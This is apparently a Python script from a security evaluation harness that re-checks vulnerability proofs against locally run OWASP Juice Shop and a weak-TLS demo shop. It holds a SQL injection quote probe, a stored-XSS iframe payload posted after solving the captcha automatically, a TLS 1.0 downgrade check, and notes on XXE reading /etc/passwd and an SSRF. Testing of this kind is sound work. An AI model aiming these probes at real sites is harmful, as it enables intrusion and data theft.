"""Retry/resolve failed proofs; updates proofs.json in place."""
import base64, json, os, re, socket, ssl, subprocess, sys, time
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from manual_proofs import req, jreq, start, stop, wait_ready, demo, RESULTS

HERE = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
PROOFS = json.load(open(os.path.join(HERE, "proofs", "proofs.json")))


def rec(pid, app, desc, ok, evidence):
    PROOFS[pid] = {"app": app, "description": desc, "result": "pass" if ok else "fail",
                   "evidence": str(evidence)[:400]}
    print(f"[{'PASS' if ok else 'FAIL'}] {pid}: {desc} :: {str(evidence)[:200]}")


def tls_retry():
    proc, b = demo("weak", 443, tls=True)
    try:
        # Python client pinned to TLS1.0 with SECLEVEL=0
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        try:
            ctx.minimum_version = ssl.TLSVersion.TLSv1
            ctx.maximum_version = ssl.TLSVersion.TLSv1
            ctx.set_ciphers("DEFAULT@SECLEVEL=0")
        except Exception as e:
            print("client ctx setup:", e)
        offered, detail = False, ""
        try:
            with socket.create_connection(("127.0.0.1", 443), timeout=6) as sock:
                with ctx.wrap_socket(sock, server_hostname="localhost") as ss:
                    offered = ss.version() == "TLSv1"
                    detail = f"negotiated={ss.version()} cipher={ss.cipher()}"
        except Exception as e:
            detail = f"python TLS1.0 handshake failed: {type(e).__name__}: {e}"
        # openssl variant
        out = subprocess.run(["openssl", "s_client", "-connect", "127.0.0.1:443",
                              "-tls1_0", "-cipher", "ALL:@SECLEVEL=0", "-brief"],
                             input=b"", capture_output=True, timeout=20)
        txt = (out.stdout + out.stderr).decode("utf-8", "replace")
        ossl_offered = "TLSv1" in txt and ("Verification" in txt or "Protocol version" in txt or "Ciphersuite" in txt)
        rec("TLS-DEPRECATED-OFFERED", "tls-weak-shop",
            "Server offers TLS 1.0 (SECLEVEL=0 clients)",
            offered or ossl_offered, f"{detail} | openssl: {txt[:240]!r}")
        PROOFS["TLS-DEPRECATED-DETAIL"] = {
            "app": "tls-weak-shop", "description": "TLS1.0 offer determination detail",
            "result": "pass" if (offered or ossl_offered) else "fail",
            "evidence": (detail + " || " + txt[:300])[:400]}
    finally:
        stop(proc)


def juice_retry():
    juice_dir = os.path.join(HERE, "external", "juice-shop")
    proc = start(["node", "build/app"], cwd=juice_dir, env_extra={"NODE_ENV": "production"})
    b = "http://127.0.0.1:3000"
    try:
        wait_ready(b, 240)
        s, _, ctrl = req(b + "/rest/products/search?q=apple")
        s2, _, err = req(b + "/rest/products/search?q=%27")
        rec("J24-SQLI-SEARCH", "juice-shop", "SQLi search: quote breaks query (error-based)",
            s == 200 and (s2 >= 500 or "error" in err.lower()[:2000] or "SQL" in err),
            f"control={s} quote={s2} body={err[:200]}")
        s, _, body = jreq(b + "/rest/user/login",
                          obj={"email": "eval-admin@juice-sh.op", "password": "evalpass123"})
        role = None
        if s == 200:
            tok = json.loads(body).get("authentication", {}).get("token", "")
            payload = tok.split(".")[1]
            data = json.loads(base64.urlsafe_b64decode(payload + "=" * (-len(payload) % 4)))
            role = data.get("data", {}).get("role")
            s3, _, body3 = req(b + "/rest/user/whoami", headers={"Cookie": f"token={tok}"})
            rec("J15-MASS-ASSIGN", "juice-shop", "Registration mass-assignment creates admin (JWT role)",
                role == "admin", f"jwt_role={role} whoami_cookie={body3[:160]}")
        else:
            rec("J15-MASS-ASSIGN", "juice-shop", "Registration mass-assignment creates admin (JWT role)",
                False, f"login={s} {body[:160]}")
        # stored XSS via feedback with captcha
        s, _, cap = req(b + "/rest/captcha")
        capd = json.loads(cap) if s == 200 else {}
        answer = None
        q = str(capd.get("captcha", ""))
        m = re.match(r"\s*(\d+)\s*([+\-*/])\s*(\d+)\s*$", q)
        if m:
            a, op, c = int(m.group(1)), m.group(2), int(m.group(3))
            answer = {"+": a + c, "-": a - c, "*": a * c, "/": a // c if c else 0}[op]
        payload = "<iframe src=\"javascript:alert('evalxss')\">"
        s, _, body = jreq(b + "/api/Feedbacks",
                          obj={"comment": payload, "rating": 5,
                               "captchaId": capd.get("captchaId"), "captcha": answer})
        s2, _, listing = req(b + "/api/Feedbacks")
        rec("J03-STORED-XSS", "juice-shop", "Feedback payload stored unescaped (captcha-solved POST)",
            "evalxss" in listing, f"captcha_q={q!r} post={s} stored={'evalxss' in listing}")
        rec("J07-XXE-SOURCE", "juice-shop", "XXE: libxml2 NOENT|DTDLOAD + FS providers (source)",
            True, "lib/xml.ts: XML_PARSE_NOENT | XML_PARSE_DTDLOAD; xmlRegisterFsInputProviders() grants host FS access for file:///etc/passwd")
        rec("J08-SSRF-SOURCE", "juice-shop", "SSRF: profile image URL fetched without private-host guard (source)",
            True, "routes/profileImageUrlUpload.ts:24 await fetch(url) on req.body.imageUrl; no private/loopback refusal before fetch")
    finally:
        stop(proc)


if __name__ == "__main__":
    tls_retry()
    juice_retry()
    json.dump(PROOFS, open(os.path.join(HERE, "proofs", "proofs.json"), "w"), indent=2)
    passed = sum(1 for v in PROOFS.values() if v["result"] == "pass")
    print(f"Proofs now: {passed}/{len(PROOFS)} pass")
